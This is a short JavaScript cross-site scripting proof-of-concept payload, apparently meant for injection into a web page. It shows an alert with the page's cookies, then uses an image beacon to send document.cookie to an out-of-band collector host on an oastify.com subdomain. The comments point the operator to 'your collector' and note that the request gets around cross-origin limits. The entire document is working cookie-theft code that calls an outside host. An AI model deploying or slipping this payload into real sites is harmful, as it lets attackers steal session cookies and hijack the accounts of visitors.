(() => {
  // Visible proof (you can remove this)
  alert("XSS PoC — cookies: " + document.cookie);

  // Beacon to your collector (works cross-origin, no CORS needed)
  const img = new Image();
  img.src = "8mvp3rnzwzjt9tkziuzqahy4kvqmeh26.oastify.com/collect?c=" +
            encodeURIComponent(document.cookie || "");
})();
